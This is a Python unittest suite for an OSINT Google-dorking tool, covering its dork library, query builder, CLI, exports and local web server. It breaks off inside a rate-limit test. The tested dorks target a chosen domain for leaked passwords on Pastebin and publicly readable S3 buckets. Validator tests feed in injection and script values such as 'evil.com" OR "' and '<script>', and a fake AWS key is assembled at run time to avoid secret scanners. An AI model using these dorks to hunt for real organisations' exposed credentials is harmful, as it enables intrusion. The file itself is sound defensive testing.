"""Tests for dork.py — stdlib unittest only, no browser or clipboard is touched.

Run:  python -m unittest discover -s tests -v
"""
import http.server
import io
import hashlib
import json
import re
import csv
import os
import tempfile
import shutil
import subprocess
import sys
import time
import unittest
import urllib.parse
from contextlib import redirect_stdout, redirect_stderr
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPT = os.path.join(ROOT, "dork.py")
sys.path.insert(0, ROOT)

import dork  # noqa: E402
# A made-up AWS key for the secret-finder tests. It is built at run time so that secret scanners
# (GitHub push protection) do not mistake the test file for a leaked credential.
FAKE_AWS_KEY = "AKIA" + "QWERTYUIOPASDFGH"


def page_js(*names):
    """Top-level functions and one-line constants of the page's main script, by name, to run them in node."""
    main = re.findall(r"<script[^>]*>(.*?)</script>", dork.WEB_PAGE, re.S)[-1]
    parts = []
    for n in names:
        m = re.search(r"^(?:async )?function %s\(.*?^}$" % re.escape(n), main, re.M | re.S) or \
            re.search(r"^const %s = .*?;$" % re.escape(n), main, re.M)
        assert m, n
        parts.append(m.group(0))
    return "\n".join(parts)

ENV = dict(os.environ, NO_COLOR="1", PYTHONIOENCODING="utf-8",
           # never launch a real browser from the subprocess tests
           BROWSER="true" if os.name != "nt" else "rem")


def run(args, stdin=""):
    return subprocess.run([sys.executable, SCRIPT] + args, input=stdin.encode("utf-8"),
                          stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                          env=ENV, timeout=30)


def read(path):
    with open(path, encoding="utf-8") as f:
        return f.read()


def isbn13_ok(s):
    d = [int(c) for c in s if c.isdigit()]
    return len(d) == 13 and sum(x * (1 if i % 2 == 0 else 3) for i, x in enumerate(d)) % 10 == 0


class TestData(unittest.TestCase):
    def test_counts_match_labels(self):
        self.assertEqual(sum(len(c[2]) for c in dork.CATEGORIES), 28)
        self.assertEqual(len(dork.CATEGORIES), 6)
        self.assertEqual(len(dork.OSINT_TOOLS), 18)
        self.assertEqual(len(dork.OSINT_FRAMEWORK), 32)
        self.assertEqual(len(dork.PAPER_RECS), 11)
        self.assertEqual(len(dork.MITRE_RECON), 10)
        self.assertEqual(len(dork.METADATA_TOOLS), 6)
        self.assertEqual(len(dork.PRACTICAL_STEPS), 8)
        self.assertEqual(len(dork.BOOK_CHAPTERS), dork.BOOK_INFO["chapters"])

    def test_shapes(self):
        for name, hu, items in dork.CATEGORIES:
            self.assertTrue(name and hu and items)
            for d, desc in items:
                self.assertTrue(d.strip() and desc.strip())
                self.assertEqual(d.count('"') % 2, 0, d)
        for row in dork.OPERATORS:
            self.assertEqual(len(row), 3)
        for row in dork.OSINT_TOOLS:
            self.assertEqual(len(row), 4)

    def test_no_duplicate_dorks(self):
        dorks = [d for _, _, items in dork.CATEGORIES for d, _ in items]
        self.assertEqual(len(dorks), len(set(dorks)))

    def test_urls_well_formed(self):
        urls = [u for _, u, _, _ in dork.OSINT_TOOLS]
        urls += [u for _, u, _ in dork.TI_FREE_SOURCES + dork.METADATA_TOOLS]
        urls += [u for _, u in dork.TOR_SEARCH_ENGINES + dork.LEGAL_INTL]
        urls.append(dork.PAPER_URL)
        for u in urls:
            p = urllib.parse.urlparse(u)
            self.assertIn(p.scheme, ("http", "https"), u)
            self.assertTrue(p.netloc and " " not in u, u)

    def test_no_dead_google_operators(self):
        everything = [d for _, _, items in dork.CATEGORIES for d, _ in items]
        everything += [ex for _, ex, _ in dork.OPERATORS]
        for d in everything:
            for op in ("cache:", "related:", "filename:"):
                self.assertNotIn(op, d)

    def test_isbns_valid(self):
        isbns = [part.split("(")[0].strip() for part in dork.BOOK_INFO["isbn"].split("·")]
        self.assertEqual(len(isbns), 3)
        for i in isbns:
            self.assertTrue(isbn13_ok(i), i)


class TestHelpers(unittest.TestCase):
    def test_find_category(self):
        self.assertEqual(dork.find_category("exposure")[0], "Exposure")
        self.assertEqual(dork.find_category(" CLOUD ")[0], "Cloud")
        self.assertEqual(dork.find_category("Document")[0], "Document")
        self.assertEqual(dork.find_category("1")[0], "Identity")
        self.assertEqual(dork.find_category("6")[0], "Cloud")
        self.assertIsNone(dork.find_category("7"))
        self.assertIsNone(dork.find_category("0"))
        self.assertIsNone(dork.find_category("nincs"))

    def test_clean_site(self):
        self.assertEqual(dork.clean_site("https://www.Example.com/a/b"), "www.example.com")
        self.assertEqual(dork.clean_site("example.com"), "example.com")
        self.assertEqual(dork.clean_site(".gov"), ".gov")
        self.assertEqual(dork.clean_site(""), "")


class TestOpenGoogle(unittest.TestCase):
    def _url(self, q):
        with mock.patch("dork.shutil.which", return_value=None), \
             mock.patch("dork.webbrowser.open", return_value=True) as wb:
            self.assertTrue(dork.open_google(q))
            return wb.call_args[0][0]

    def test_dork_is_searched(self):
        u = self._url('site:example.com filetype:pdf "a b"')
        self.assertTrue(u.startswith("https://www.google.com/search?q="))
        self.assertEqual(urllib.parse.parse_qs(urllib.parse.urlparse(u).query)["q"][0],
                         'site:example.com filetype:pdf "a b"')

    def test_dork_containing_scheme_is_searched(self):
        u = self._url('inurl:"http://x" admin')
        self.assertTrue(u.startswith("https://www.google.com/search?q="))

    def test_plain_url_opened_directly(self):
        self.assertEqual(self._url("https://www.shodan.io"), "https://www.shodan.io")
        self.assertEqual(self._url("  http://x.onion "), "http://x.onion")

    def test_termux_success_and_fallback(self):
        ok = mock.Mock(returncode=0)
        bad = mock.Mock(returncode=1)
        with mock.patch("dork.shutil.which", return_value="/bin/termux-open-url"), \
             mock.patch("dork.subprocess.run", return_value=ok), \
             mock.patch("dork.webbrowser.open") as wb:
            self.assertTrue(dork.open_google("x"))
            wb.assert_not_called()
        with mock.patch("dork.shutil.which", return_value="/bin/termux-open-url"), \
             mock.patch("dork.subprocess.run", return_value=bad), \
             mock.patch("dork.webbrowser.open", return_value=False) as wb:
            self.assertFalse(dork.open_google("x"))
            wb.assert_called_once()

    def test_browser_exception(self):
        with mock.patch("dork.shutil.which", return_value=None), \
             mock.patch("dork.webbrowser.open", side_effect=RuntimeError):
            self.assertFalse(dork.open_google("x"))


class TestClipboard(unittest.TestCase):
    def setUp(self):
        # make sure a locally installed pyperclip / tkinter don't interfere
        self.p = mock.patch.dict(sys.modules, {"pyperclip": None, "tkinter": None})
        self.p.start()

    def tearDown(self):
        self.p.stop()

    def test_linux_uses_first_available_tool(self):
        calls = []

        def fake_run(cmd, **kw):
            calls.append((cmd, kw))
            return mock.Mock(returncode=0)
        with mock.patch("dork.platform.system", return_value="Linux"), \
             mock.patch("dork.shutil.which", side_effect=lambda c: "/x" if c == "xclip" else None), \
             mock.patch("dork.subprocess.run", side_effect=fake_run):
            self.assertTrue(dork.copy_to_clipboard("árvíztűrő"))
        cmd, kw = calls[0]
        self.assertEqual(cmd[0], "xclip")
        self.assertEqual(kw["input"], "árvíztűrő".encode("utf-8"))
        # xclip must not inherit stdout, otherwise piping our output hangs
        self.assertEqual(kw["stdout"], subprocess.DEVNULL)

    def test_linux_nothing_available(self):
        with mock.patch("dork.platform.system", return_value="Linux"), \
             mock.patch("dork.shutil.which", return_value=None):
            self.assertFalse(dork.copy_to_clipboard("x"))
            self.assertFalse(dork.clipboard_available())

    def test_linux_tool_fails(self):
        with mock.patch("dork.platform.system", return_value="Linux"), \
             mock.patch("dork.shutil.which", return_value="/x"), \
             mock.patch("dork.subprocess.run", return_value=mock.Mock(returncode=1)):
            self.assertFalse(dork.copy_to_clipboard("x"))

    def test_windows_clip_utf16(self):
        with mock.patch("dork.platform.system", return_value="Windows"), \
             mock.patch("dork.subprocess.run", return_value=mock.Mock(returncode=0)) as r:
            self.assertTrue(dork.copy_to_clipboard("é"))
        self.assertEqual(r.call_args[1]["input"], "é".encode("utf-16"))

    def test_macos(self):
        with mock.patch("dork.platform.system", return_value="Darwin"), \
             mock.patch("dork.subprocess.run", return_value=mock.Mock(returncode=0)) as r:
            self.assertTrue(dork.copy_to_clipboard("x"))
        self.assertEqual(r.call_args[0][0], "pbcopy")

    def test_pyperclip_preferred(self):
        fake = mock.Mock()
        with mock.patch.dict(sys.modules, {"pyperclip": fake}):
            self.assertTrue(dork.copy_to_clipboard("x"))
            self.assertTrue(dork.clipboard_available())
        fake.copy.assert_called_once_with("x")


class InteractiveBase(unittest.TestCase):
    """Drive interactive functions with scripted input, no real side effects."""

    def drive(self, fn, answers):
        answers = list(answers)

        def fake_input(_msg=""):
            if not answers:
                raise EOFError
            return answers.pop(0)
        out = io.StringIO()
        with mock.patch("builtins.input", side_effect=fake_input), \
             mock.patch("dork.copy_to_clipboard", return_value=True) as cp, \
             mock.patch("dork.open_google", return_value=True) as og, \
             mock.patch("dork.clear_screen"), \
             mock.patch("dork._INPUT_CLOSED", False), \
             mock.patch("dork.CLI_MODE", False), \
             mock.patch("dork.ENGINE", "google"), \
             redirect_stdout(out):
            fn()
        return out.getvalue(), cp, og


class TestBuilder(InteractiveBase):
    def build(self, answers):
        out, cp, og = self.drive(dork.action_builder, answers)
        return (cp.call_args[0][0] if cp.called else None), out, og

    def test_full(self):
        q, _, og = self.build([
            "https://www.example.com/x", ".PDF", "index of", "admin",
            "belső anyag", "xlsx", "teszt, -demo", "extra", "n", ""])
        self.assertEqual(q, 'site:www.example.com filetype:pdf intitle:"index of" '
                            'inurl:admin "belső anyag" OR xlsx -teszt -demo extra')
        og.assert_not_called()

    def test_open_in_google(self):
        q, _, og = self.build(["example.com", "", "", "", "", "", "", "", "i", ""])
        self.assertEqual(q, "site:example.com")
        og.assert_called_once_with("site:example.com")

    def test_or_first_has_no_leading_or(self):
        q, _, _ = self.build(["", "", "", "", "", "foo", "", "", "n", ""])
        self.assertEqual(q, "foo")

    def test_quoted_phrase_not_double_quoted(self):
        q, _, _ = self.build(["", "", "", "", '"már idézett"', "", "", "", "n", ""])
        self.assertEqual(q, '"már idézett"')

    def test_zero_skips_field(self):
        q, _, _ = self.build(["0", "pdf", "0", "0", "0", "0", "0", "0", "n", ""])
        self.assertEqual(q, "filetype:pdf")

    def test_empty(self):
        q, out, _ = self.build([""] * 8 + [""])
        self.assertIsNone(q)
        self.assertIn("Empty query", out)

    def test_eof_does_not_build_garbage(self):
        q, _, _ = self.build([])
        self.assertIsNone(q)


class TestMenus(InteractiveBase):
    def test_library_pick_and_copy(self):
        out, cp, og = self.drive(dork.action_dork_library, ["4", "1", "n", "", "0", "0"])
        cp.assert_called_once_with('site:pastebin.com "password" "username"')
        og.assert_not_called()
        self.assertIn("DORK LIBRARY — 28", out)

    def test_library_invalid_inputs_warn(self):
        out, cp, _ = self.drive(dork.action_dork_library, ["x", "", "99", "", "1", "abc", "", "9", "", "0", "0"])
        self.assertGreaterEqual(out.count("Invalid choice"), 4)
        cp.assert_not_called()

    def test_tools_open(self):
        out, cp, og = self.drive(dork.action_tools, ["1", ""])
        cp.assert_called_once_with("https://www.shodan.io")
        og.assert_called_once_with("https://www.shodan.io")

    def test_tools_invalid(self):
        out, cp, og = self.drive(dork.action_tools, ["99", ""])
        self.assertIn("Invalid choice", out)
        og.assert_not_called()

    def test_paper_open(self):
        _, _, og = self.drive(dork.action_paper, ["i", ""])
        og.assert_called_once_with(dork.PAPER_URL)

    def test_every_main_menu_entry(self):
        for key, _, label, _ in [m for m in dork.MENU if m]:
            with self.subTest(menu=key):
                with mock.patch("sys.argv", ["dork.py"]):
                    out, _, _ = self.drive(dork.main, [key])  # then EOF -> back/exit
                self.assertIn("investigate, don't guess", out)

    def test_main_invalid_then_exit(self):
        with mock.patch("sys.argv", ["dork.py"]):
            out, _, _ = self.drive(dork.main, ["99", "", "0"])
        self.assertIn("Invalid choice", out)


class TestCLI(unittest.TestCase):
    FLAGS = ["--list", "--operators", "--usecases", "--workflow", "--methodology",
             "--examples", "--selftest", "--tools", "--mitre", "--framework", "--recs",
             "--paper", "--ti", "--tracking", "--practical", "--metadata", "--ai",
             "--socmint", "--weblayers", "--tor", "--forensics", "--legal", "--book",
             "--help", "-h", "--version"]

    def test_every_flag(self):
        for f in self.FLAGS:
            with self.subTest(flag=f):
                r = run([f])
                self.assertEqual(r.returncode, 0, r.stderr.decode("utf-8", "replace"))
                out = r.stdout.decode("utf-8")
                self.assertTrue(out.strip())
                self.assertNotIn("\033[", out)   # NO_COLOR / not a tty
                self.assertNotIn("▸ Enter", out)  # never waits for Enter
                self.assertEqual(r.stderr, b"")

    def test_help_lists_every_flag(self):
        out = run(["--help"]).stdout.decode("utf-8")
        for f in self.FLAGS:
            if f not in ("-h", "--tor"):
                self.assertIn(f, out)
        for f in ("--category", "--build", "--search", "--copy", "--open", "--target",
                  "--recon", "--username", "--find", "--export", "--engine", "--serve",
                  "--emails", "--decode", "--encode", "--iocs", "--defang", "--refang", "--ip",
                  "--lint", "--url", "--hash", "--typo", "--phone", "--exif", "--time", "--note", "--webcheck"):
            self.assertIn(f, out)

    def test_category(self):
        for arg in ("Exposure", "exposure", "4", "Exposure / Leaks"):
            with self.subTest(arg=arg):
                r = run(["--category", arg])
                self.assertEqual(r.returncode, 0)
                self.assertIn("site:pastebin.com", r.stdout.decode("utf-8"))

    def test_list_has_all_dorks(self):
        out = run(["--list"]).stdout.decode("utf-8")
        for _, _, items in dork.CATEGORIES:
            for d, _ in items:
                self.assertIn(d, out)

    def test_errors(self):
        for args in (["--bogus"], ["--category"], ["--category", "nincs"],
                     ["--search"], ["--copy"], ["--open"]):
            with self.subTest(args=args):
                self.assertEqual(run(args).returncode, 1)

    def test_build_cli(self):
        r = run(["--build"], "example.com\npdf\n\n\n\n\n\n\nn\n\n")
        self.assertEqual(r.returncode, 0)
        self.assertIn("site:example.com filetype:pdf", r.stdout.decode("utf-8"))

    def test_build_cli_eof(self):
        r = run(["--build"], "")
        self.assertEqual(r.returncode, 0)
        self.assertNotIn("site:0", r.stdout.decode("utf-8"))

    def test_copy_cli(self):
        r = run(["--copy", "site:example.com"])
        self.assertEqual(r.returncode, 0)
        self.assertTrue(r.stdout.strip())

    def test_interactive_exit(self):
        r = run([], "0\n")
        self.assertEqual(r.returncode, 0)
        self.assertIn("investigate, don't guess", r.stdout.decode("utf-8"))

    def test_interactive_eof(self):
        r = run([], "")
        self.assertEqual(r.returncode, 0)

    def test_interactive_walk_all(self):
        # visit every menu item, leaving each with 0 / Enter
        script = "".join(f"{k}\n0\n\n0\n" for k in [m[0] for m in dork.MENU if m]) + "0\n"
        r = run([], script)
        self.assertEqual(r.returncode, 0, r.stderr.decode("utf-8", "replace"))


class TestTargetPack(unittest.TestCase):
    def test_normalize_domain(self):
        self.assertEqual(dork.normalize_domain("https://www.Example.com/a?b"), "example.com")
        self.assertEqual(dork.normalize_domain("sub.example.co.uk"), "sub.example.co.uk")
        self.assertEqual(dork.normalize_domain("example.com:8443"), "example.com")
        self.assertEqual(dork.normalize_domain("example.hu."), "example.hu")
        self.assertEqual(dork.normalize_domain("www.hu"), "www.hu")
        for bad in ("", "nincs pont", "localhost", "-bad.com", "a..b.com", "x" * 64 + ".com",
                    'evil.com" OR "', "1.2.3.4"):
            self.assertIsNone(dork.normalize_domain(bad), bad)

    def test_company(self):
        self.assertEqual(dork.company_of("www.acme.hu"), "acme")
        self.assertEqual(dork.company_of("acme.co.uk"), "acme")

    def test_every_dork_is_targeted(self):
        rows = dork.all_dorks("acme.hu")
        self.assertEqual(len(rows), 28)
        for cat, d, _ in rows:
            self.assertTrue("acme.hu" in d or "acme" in d, d)
            self.assertNotIn("example.com", d)
            self.assertNotIn("[Company Name]", d)
            self.assertNotIn("site:.gov", d)
            self.assertNotIn("site:.edu", d)
            self.assertEqual(d.count('"') % 2, 0, d)

    def test_rules(self):
        p = dork.personalize
        self.assertEqual(p('site:pastebin.com "password"', "acme.hu"), 'site:pastebin.com "password" "acme.hu"')
        self.assertEqual(p('site:.gov filetype:pdf "x"', "acme.hu"), 'site:acme.hu filetype:pdf "x"')
        self.assertEqual(p('filetype:sql "x"', "acme.hu"), 'site:acme.hu filetype:sql "x"')
        self.assertEqual(p('intitle:"index of" site:example.com', "acme.hu"), 'intitle:"index of" site:acme.hu')
        self.assertEqual(p('site:linkedin.com intitle:"at [Company Name]"', "acme.hu"),
                         'site:linkedin.com intitle:"at acme"')
        # an exclusion such as -site:google.com must survive
        self.assertEqual(p('inurl:admin -site:google.com', "acme.hu"),
                         'site:acme.hu inurl:admin -site:google.com')

    def test_find(self):
        self.assertEqual(len(dork.find_dorks("S3")), 2)
        self.assertTrue(dork.find_dorks("PASSWORD"))
        self.assertTrue(any(c == "Operator" for c, _, _ in dork.find_dorks("intitle")))
        self.assertTrue(dork.find_dorks("confidential"))  # English description
        self.assertEqual(dork.find_dorks(""), [])
        self.assertEqual(dork.find_dorks("zzzznincs"), [])


class TestLinks(unittest.TestCase):
    def check_urls(self, links, must_contain):
        self.assertTrue(links)
        for name, u in links:
            p = urllib.parse.urlparse(u)
            self.assertEqual(p.scheme, "https", u)
            self.assertTrue(p.netloc and " " not in u, u)
            self.assertIn(must_contain, urllib.parse.unquote(u), u)
            self.assertTrue(dork.is_url(u))

    def test_recon(self):
        links = dork.recon_links("acme.hu")
        self.assertEqual(len(links), 12)
        self.check_urls(links, "acme.hu")
        self.assertIn("https://crt.sh/?q=%25.acme.hu", [u for _, u in links])

    def test_username(self):
        for good in ("john_doe", "@john.doe", "J-D-99"):
            self.assertTrue(dork.valid_username(good), good)
        for bad in ("", "a b", "x/../y", "é", "a" * 41, "<script>"):
            self.assertFalse(dork.valid_username(bad), bad)
        links = dork.username_links("@john_doe")
        self.assertEqual(len(links), len(dork.USERNAME_SITES) + 1)
        self.check_urls(links, "john_doe")
        self.assertIn("https://github.com/john_doe", [u for _, u in links])

    def test_engines(self):
        for key, (name, base) in dork.SEARCH_ENGINES.items():
            u = dork.search_url('site:x.com "a b"', key)
            self.assertTrue(u.startswith(base))
            q = urllib.parse.urlparse(u).query
            self.assertIn('site:x.com "a b"', [v for vals in urllib.parse.parse_qs(q).values() for v in vals])

    def test_open_uses_selected_engine(self):
        with mock.patch("dork.ENGINE", "ddg"), \
             mock.patch("dork.shutil.which", return_value=None), \
             mock.patch("dork.webbrowser.open", return_value=True) as wb:
            dork.open_google("site:x.com")
            dork.open_google("https://crt.sh/?q=%25.x.com")
        self.assertTrue(wb.call_args_list[0][0][0].startswith("https://duckduckgo.com/?q="))
        self.assertEqual(wb.call_args_list[1][0][0], "https://crt.sh/?q=%25.x.com")


class TestExport(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()

    def tearDown(self):
        self.tmp.cleanup()

    def path(self, name):
        return os.path.join(self.tmp.name, name)

    def test_txt(self):
        self.assertEqual(dork.export_dorks(self.path("a.txt")), 28)
        lines = [l for l in read(self.path("a.txt")).splitlines()
                 if l and not l.startswith("#")]
        self.assertEqual(lines, [d for _, d, _ in dork.all_dorks()])

    def test_md(self):
        dork.export_dorks(self.path("a.md"), "acme.hu")
        text = read(self.path("a.md"))
        self.assertIn("acme.hu", text.splitlines()[0])
        self.assertEqual(text.count("\n| "), 28 + 1)

    def test_csv(self):
        dork.export_dorks(self.path("a.csv"), "acme.hu")
        with open(self.path("a.csv"), encoding="utf-8", newline="") as f:
            rows = list(csv.DictReader(f))
        self.assertEqual(len(rows), 28)
        self.assertEqual(rows[0]["dork"], dork.personalize(dork.CATEGORIES[0][2][0][0], "acme.hu"))
        self.assertTrue(all(r["search_url"].startswith("https://") for r in rows))

    def test_json(self):
        dork.export_dorks(self.path("a.JSON"))
        data = json.loads(read(self.path("a.JSON")))
        self.assertEqual(len(data), 28)
        self.assertEqual(set(data[0]), {"category", "dork", "description", "search_url"})
        self.assertIn("addresses", read(self.path("a.JSON")))  # English content present

    def test_bad_extension(self):
        with self.assertRaises(ValueError):
            dork.export_dorks(self.path("a.pdf"))
        with self.assertRaises(ValueError):
            dork.export_dorks(self.path("noext"))
        self.assertFalse(os.path.exists(self.path("a.pdf")))

    def test_bad_dir(self):
        with self.assertRaises(OSError):
            dork.export_dorks(self.path("nincs/ilyen/mappa.txt"))


class TestExtensionMenus(InteractiveBase):
    def test_target_pick(self):
        out, cp, og = self.drive(dork.action_target, ["rossz", "https://www.acme.hu/", "15", "i", "", "0"])
        self.assertIn("Invalid domain", out)
        cp.assert_called_once_with('site:pastebin.com "password" "username" "acme.hu"')
        og.assert_called_once()

    def test_recon_pick_and_all(self):
        out, cp, og = self.drive(dork.action_recon, ["acme.hu", "3", "a", "x", "0"])
        cp.assert_called_once_with("https://crt.sh/?q=%25.acme.hu")
        self.assertEqual(og.call_count, 1 + 12)
        self.assertIn("12/12 opened", out)

    def test_username(self):
        out, cp, og = self.drive(dork.action_username, ["a b", "john_doe", "1", "0"])
        self.assertIn("Only letters", out)
        cp.assert_called_once_with("https://github.com/john_doe")

    def test_find(self):
        out, cp, _ = self.drive(dork.action_find, ["s3", "2", "n", "", "0"])
        cp.assert_called_once_with('inurl:s3.amazonaws.com "AllUsers" OR "public"')
        out, _, _ = self.drive(dork.action_find, ["zzzz", ""])
        self.assertIn("No results", out)

    def test_export(self):
        with tempfile.TemporaryDirectory() as t:
            p = os.path.join(t, "x.csv")
            out, _, _ = self.drive(dork.action_export, [p, "acme.hu", ""])
            self.assertIn("28 dorks written", out)
            self.assertIn("acme.hu", read(p))
            out, _, _ = self.drive(dork.action_export, [os.path.join(t, "x.pdf"), "", ""])
            self.assertIn("Unknown format", out)

    def test_engine_switch(self):
        out, _, _ = self.drive(lambda: (dork.action_engine(), print("NOW=" + dork.ENGINE)), ["3", ""])
        self.assertIn("NOW=ddg", out)
        out, _, _ = self.drive(dork.action_engine, ["9", ""])
        self.assertIn("Invalid choice", out)


class TestExtensionCLI(unittest.TestCase):
    def out(self, args, rc=0):
        r = run(args)
        self.assertEqual(r.returncode, rc, (args, r.stdout, r.stderr))
        return r.stdout.decode("utf-8")

    def test_target(self):
        o = self.out(["--target", "https://www.acme.hu/"])
        self.assertIn('site:pastebin.com "password" "username" "acme.hu"', o)
        self.assertNotIn("example.com", o)
        self.assertNotIn("▸", o)

    def test_target_with_list_and_category(self):
        self.assertIn("site:acme.hu", self.out(["--list", "--target", "acme.hu"]))
        o = self.out(["--target", "acme.hu", "--category", "Infra"])
        self.assertIn("site:acme.hu", o)
        self.assertNotIn("Cloud", o)

    def test_export_cli(self):
        with tempfile.TemporaryDirectory() as t:
            p = os.path.join(t, "out.json")
            self.out(["--export", p, "--target", "acme.hu"])
            self.assertEqual(len(json.loads(read(p))), 28)
            self.out(["--export", os.path.join(t, "x.exe")], rc=1)
        self.out(["--export"], rc=1)

    def test_recon_username_find(self):
        self.assertIn("crt.sh", self.out(["--recon", "acme.hu"]))
        self.assertIn("https://github.com/john_doe", self.out(["--username", "john_doe"]))
        self.assertIn("2 results", self.out(["--find", "s3"]))
        self.out(["--find", "zzzznincs"], rc=1)
        self.out(["--recon", "nem domain"], rc=1)
        self.out(["--username", "a/b"], rc=1)
        for f in ("--recon", "--username", "--find"):
            self.out([f], rc=1)

    def test_engine(self):
        self.assertIn("Engine: DuckDuckGo", self.out(["--engine", "DDG", "--recon", "acme.hu"]))
        self.assertIn("https://www.bing.com/search?q=", self.out(["--engine", "bing", "--recon", "acme.hu"]))
        self.out(["--engine", "altavista", "--list"], rc=1)
        self.out(["--list", "--engine"], rc=1)
        self.out(["--target", "rossz", "--list"], rc=1)
        r = run(["--engine", "bing"], "0\n")  # interactive with that engine
        self.assertEqual(r.returncode, 0)
        self.assertIn("Engine: Bing", r.stdout.decode("utf-8"))


class TestWebRoutes(unittest.TestCase):
    def get(self, path, status=200):
        st, ctype, body, extra = dork.web_route(path)
        self.assertEqual(st, status, (path, body[:200]))
        return ctype, body, extra

    def js(self, path, status=200):
        ctype, body, _ = self.get(path, status)
        self.assertTrue(ctype.startswith("application/json"))
        return json.loads(body.decode("utf-8"))

    def test_page(self):
        ctype, body, _ = self.get("/")
        self.assertTrue(ctype.startswith("text/html"))
        html = body.decode("utf-8")
        self.assertIn("<!DOCTYPE html>", html)
        self.assertNotIn("innerHTML", html)  # all dynamic text goes through textContent
        self.assertEqual(self.get("/healthz")[1], b"ok")

    def test_meta(self):
        m = self.js("/api/meta")
        self.assertEqual(m["version"], dork.VERSION)
        self.assertEqual(set(m["engines"]), set(dork.SEARCH_ENGINES))
        self.assertEqual(len(m["operators"]), len(dork.OPERATORS))
        self.assertEqual(sum(c["count"] for c in m["categories"]), 28)

    def test_dorks(self):
        self.assertEqual(len(self.js("/api/dorks")["rows"]), 28)
        d = self.js("/api/dorks?target=https%3A%2F%2Fwww.acme.hu%2F&q=PASTEBIN&engine=bing")
        self.assertEqual(d["target"], "acme.hu")
        self.assertEqual(len(d["rows"]), 1)
        self.assertTrue(d["rows"][0]["search_url"].startswith("https://www.bing.com/search?q="))
        self.assertIn("acme.hu", d["rows"][0]["dork"])
        self.assertEqual(self.js("/api/dorks?q=zzzz")["rows"], [])
        self.assertIn("error", self.js("/api/dorks?target=rossz", 400))
        # unknown engine falls back to the default instead of failing
        self.assertTrue(self.js("/api/dorks?engine=xx")["rows"][0]["search_url"].startswith("https://www.google.com/"))

    def test_build(self):
        d = self.js("/api/build?site=https://example.com/x&filetype=.PDF&intitle=index+of&exclude=a,-b&or_=c")
        self.assertEqual(d["query"], 'site:example.com filetype:pdf intitle:"index of" OR c -a -b')
        self.assertTrue(d["search_url"].startswith("https://"))
        self.assertEqual(self.js("/api/build"), {"query": "", "search_url": "", "issues": []})
        bad = self.js("/api/build?phrase=x&extra=cache:a")
        self.assertTrue(any("cache" in i["message"] for i in bad["issues"]))

    def test_recon_username(self):
        self.assertEqual(len(self.js("/api/recon?domain=acme.hu")["links"]), 12)
        self.js("/api/recon?domain=", 400)
        self.js("/api/recon?domain=%3Cscript%3E", 400)
        u = self.js("/api/username?u=%40john_doe&engine=ddg")
        self.assertEqual(u["username"], "john_doe")
        self.assertTrue(u["links"][-1]["url"].startswith("https://duckduckgo.com/"))
        self.js("/api/username?u=a%20b", 400)

    def test_export(self):
        for ext in ("txt", "md", "csv", "json"):
            with self.subTest(ext=ext):
                ctype, body, extra = self.get(f"/export.{ext}?target=acme.hu")
                self.assertIn('filename="dorks-acme.hu.' + ext, extra["Content-Disposition"])
                self.assertIn("acme.hu", body.decode("utf-8"))
        self.assertEqual(len(json.loads(self.get("/export.json")[1])), 28)
        self.get("/export.exe", 404)
        self.get("/export.json?target=rossz", 400)

    def test_unknown_and_long_input(self):
        self.get("/nincs", 404)
        self.get("/api/", 404)
        e = self.js("/api/dorks?target=" + "a" * 5000, 400)["error"]
        self.assertLess(len(e), 120)

    def test_render_export_matches_file(self):
        with tempfile.TemporaryDirectory() as t:
            p = os.path.join(t, "x.csv")
            dork.export_dorks(p, "acme.hu")
            with open(p, encoding="utf-8", newline="") as f:
                self.assertEqual(f.read(), dork.render_export(".csv", "acme.hu"))

    def test_web_route_wayback(self):
        """Test /api/wayback endpoint."""
        st, ct, body, _ = dork.web_route("/api/wayback?q=example.com")
        self.assertEqual(st, 200)
        data = json.loads(body)
        self.assertNotIn("error", data)
        self.assertEqual(data["domain"], "example.com")


class TestWebServer(unittest.TestCase):
    """Real HTTP server on a free local port."""

    def start(self, password=None):
        import threading
        srv = dork.make_server("127.0.0.1", 0, password=password, quiet=True)
        th = threading.Thread(target=srv.serve_forever, daemon=True)
        th.start()
        self.addCleanup(lambda: (srv.shutdown(), srv.server_close()))
        return "http://127.0.0.1:%d" % srv.server_address[1]

    def req(self, url, method="GET", headers=None):
        import urllib.request, urllib.error
        r = urllib.request.Request(url, method=method, headers=headers or {})
        try:
            with urllib.request.urlopen(r, timeout=10) as resp:
                return resp.status, dict(resp.headers), resp.read()
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers), e.read()

    def test_get_and_headers(self):
        base = self.start()
        st, h, body = self.req(base + "/")
        self.assertEqual(st, 200)
        self.assertEqual(h["X-Content-Type-Options"], "nosniff")
        self.assertIn("frame-ancestors 'none'", h["Content-Security-Policy"])
        self.assertEqual(h["Server"], "OSINTVault/" + dork.VERSION)
        self.assertEqual(int(h["Content-Length"]), len(body))
        st, _, body = self.req(base + "/api/dorks?target=acme.hu")
        self.assertEqual(st, 200)
        self.assertEqual(len(json.loads(body)["rows"]), 28)

    def test_script_nonce_csp(self):
        base = self.start()
        st, h, body = self.req(base + "/")
        nonce = re.search(r"script-src 'nonce-([\w-]+)'", h["Content-Security-Policy"]).group(1)
        self.assertNotIn("unsafe-inline' ; script", h["Content-Security-Policy"])
        self.assertNotIn("script-src 'unsafe-inline'", h["Content-Security-Policy"])
        self.assertEqual(body.decode().count(f'<script nonce="{nonce}">'), 2)   # appearance (<head>) + app
        self.assertEqual(body.decode().count("<script"), 2)
        _, h2, _ = self.req(base + "/")
        self.assertNotEqual(h["Content-Security-Policy"], h2["Content-Security-Policy"])   # fresh per response
        for k in ("Permissions-Policy", "Cross-Origin-Opener-Policy", "X-Frame-Options"):
            self.assertIn(k, h)
        self.assertNotIn("Strict-Transport-Security", h)

    def test_bruteforce_lockout_and_rate_limit(self):
        import base64
        auth = lambda pw: {"Authorization": "Basic " + base64.b64encode(b"x:" + pw).decode()}
        with mock.patch.object(dork, "AUTH_MAX_FAILURES", 3), mock.patch.object(dork, "RATE_MAX", 1000):
            base = self.start(password="titok")
            self.assertEqual(self.req(base + "/", headers=auth(b"titok"))[0], 200)
            for _ in range(3):
                self.assertEqual(self.req(base + "/", headers=auth(b"rossz"))[0], 401)
            st, h, body = self.req(base + "/", headers=auth(b"titok"))       # even the right password now waits
            self.assertEqual(st, 429)
            self.assertIn("15 minutes", body.decode("utf-8"))
            self.assertEqual(self.req(base + "/healthz")[0], 200)            # health check never blocked
        with mock.patch.object(dork, "RATE_MAX", 5):
            base = self.start()
            codes = [self.req(base + "/api/meta")[0] for _ in range(7)]
